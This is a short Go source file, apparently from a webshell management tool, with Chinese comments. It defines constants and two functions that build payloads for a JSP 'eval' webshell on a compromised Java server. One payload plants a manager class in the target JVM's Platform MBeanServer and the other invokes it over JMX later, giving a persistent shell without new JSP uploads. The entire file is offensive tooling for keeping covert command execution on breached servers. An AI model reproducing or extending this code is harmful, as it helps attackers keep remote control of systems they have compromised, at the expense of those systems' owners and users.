package jpsexec

// JSP 常驻 Shell 使用两个预编译 class（不修改/不重新上传 JSP 壳）：
//   - AsShellMgr：第一次请求下发，注册到目标 JVM 的 Platform MBeanServer；
//   - AsShellCall：后续请求下发的小入口，只通过 JMX 调用已注册的管理器。
//
// JSP EVAL 壳本来就是"defineClass + call()"，所以这两个 class 和 AsCmd 一样
// 直接走现有薄容器，目标端不需要任何新 JSP 文件。
const (
	PersistMagic = "__ASPS__"
	PersistExec  = "exec"
	PersistClose = "close"
)

// PersistMgrPayload 第一次请求：携带管理器 class（约 12KB 二进制）。
func PersistMgrPayload(args ...string) string {
	return buildASEX(1, mustClass("AsShellMgr.class"), args)
}

// PersistCallPayload 后续请求：只携带约 1.5KB 的 JMX 调用入口。
func PersistCallPayload(args ...string) string {
	return buildASEX(1, mustClass("AsShellCall.class"), args)
}
